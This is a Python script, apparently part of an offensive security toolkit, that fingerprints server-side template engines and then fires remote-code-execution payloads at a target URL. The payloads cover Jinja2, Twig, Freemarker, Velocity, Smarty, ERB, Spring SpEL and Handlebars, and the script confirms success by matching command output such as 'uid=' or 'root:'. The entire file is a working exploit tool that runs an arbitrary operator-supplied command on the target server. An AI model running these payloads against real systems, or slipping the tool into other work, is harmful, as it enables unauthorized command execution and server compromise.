#!/usr/bin/env python3
"""offensive-ssti - template injection operator.

Detects the template engine with arithmetic probes, then emits engine-specific
RCE payloads (Jinja2, Twig, Freemarker, Velocity, Smarty, Handlebars, ERB, Jade,
Spring SpEL) and optionally delivers them.
"""
import argparse
import os
import re
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

PROBES = {
    "jinja2": ("{{7*7}}", "49"),
    "twig": ("{{7*'7'}}", "7777777"),
    "freemarker": ("${7*7}", "49"),
    "velocity": ("#set($x=7*7)$x", "49"),
    "smarty": ("{7*7}", "49"),
    "handlebars": ("{{#with 7 as |x|}}{{x}}{{/with}}", "7"),
    "erb": ("<%= 7*7 %>", "49"),
    "spring": ("${7*7}", "49"),
    "jade": ("#{7*7}", "49"),
    "polyglot": ("${{7*7}}%{[7*7]}", "49"),
}

RCE = {
    "jinja2": [
        "{{ config.__class__.__init__.__globals__['os'].popen('{c}').read() }}",
        "{{ cycler.__init__.__globals__.os.popen('{c}').read() }}",
        "{{ lipsum.__globals__['os'].popen('{c}').read() }}",
        "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('{c}').read() }}",
    ],
    "twig": [
        "{{['{c}']|filter('system')}}",
        "{{['{c}']|map('system')|join}}",
        "{{_self.env.registerUndefinedFilterCallback('system')}}{{{{_self.env.getFilter('{c}')}}}}",
    ],
    "freemarker": [
        '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("{c}")}',
        '${"freemarker.template.utility.Execute"?new()("{c}")}',
    ],
    "velocity": [
        "#set($rt=$x.class.forName('java.lang.Runtime').getRuntime())"
        "#set($p=$rt.exec('{c}'))$p",
    ],
    "smarty": ["{system('{c}')}", "{php}system('{c}');{/php}"],
    "erb": ["<%= system('{c}') %>", "<%= `{c}` %>", "<%= IO.popen('{c}').read %>"],
    "spring": [
        "${T(java.lang.Runtime).getRuntime().exec('{c}')}",
        "*{T(java.lang.Runtime).getRuntime().exec('{c}')}",
    ],
    "handlebars": ['{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}'
                   '{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{/with}}{{/with}}{{/with}}'],
}


def build(url, payload):
    if "FUZZ" in url:
        return url.replace("FUZZ", urllib.parse.quote(payload, safe=""))
    base, qs = url.split("?", 1)
    params = dict(urllib.parse.parse_qsl(qs))
    for k in params:
        params[k] = payload
    return base + "?" + urllib.parse.urlencode(params)


def detect(url, timeout):
    log.info("fingerprint engine")
    for engine, (probe, expect) in PROBES.items():
        r = net.get(build(url, probe), timeout=timeout)
        if expect in r.text and probe not in r.text:
            log.ok(f"{engine}: {probe!r} -> {expect}")
            return engine, r
        if expect in r.text:
            log.info(f"{engine}: kemungkinan (refleksi mentah, cek manual)")
    # numeric fallback: cari 49 di dekat refleksi
    r = net.get(build(url, "{{7*7}}"), timeout=timeout)
    if "49" in r.text:
        return "jinja2?", r
    return None, None


def run(a):
    log.banner("ssti")
    if not a.url:
        for engine, payloads in RCE.items():
            log.info(engine)
            for p in payloads:
                print("    " + p.format(c=a.cmd))
        return 0

    engine, base_resp = detect(a.url, a.timeout)
    if not engine:
        log.warn("nol indikator; coba payload manual: ${{7*7}} {{{{7*7}}}} <%= 7*7 %>")
        return 1
    engine = engine.replace("?", "")
    log.ok(f"engine: {engine}")

    payloads = RCE.get(engine, [])
    if not payloads:
        log.warn(f"payload RCE untuk {engine} belum ada di modul ini")
        return 1
    for p in payloads:
        pl = p.format(c=a.cmd)
        r = net.get(build(a.url, pl), timeout=a.timeout)
        out = r.text
        marker = re.search(r"(uid=\d+.*|root:.*|total \d+|mred-[a-z0-9]+)", out)
        status = "RCE" if marker else f"{r.status}/{r.length}b"
        log.ok(f"{status}: {pl[:70]}")
        if marker:
            log.raw("    " + marker.group(0)[:200])
            if a.evidence:
                log.evidence(a.evidence, "ssti.jsonl",
                             {"url": a.url, "engine": engine, "payload": pl,
                              "output": marker.group(0)[:500]})
            return 0
    return 1


def add_args(p):
    p.add_argument("--url", default="", help="URL dengan FUZZ atau ?q=1")
    p.add_argument("--cmd", default="id")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_ssti", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
